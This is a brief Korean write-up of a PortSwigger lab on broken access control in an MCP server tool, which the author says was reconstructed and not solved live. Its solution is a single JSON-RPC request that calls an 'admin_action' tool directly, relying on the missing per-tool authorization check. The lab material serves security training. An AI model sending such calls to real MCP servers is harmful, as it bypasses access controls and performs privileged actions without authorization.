# MCP 서버 도구의 접근 통제 결함

- 원문: [Lab](https://portswigger.net/web-security/mcp/lab-broken-access-control-in-an-mcp-tool)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

MCP 서버 도구의 접근 통제 결함.

## 풀이

권한이 없어야 할 도구/동작을 직접 호출.

```
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"admin_action","arguments":{}}}
```

## 포인트

- 도구별 인가 검사 부재.
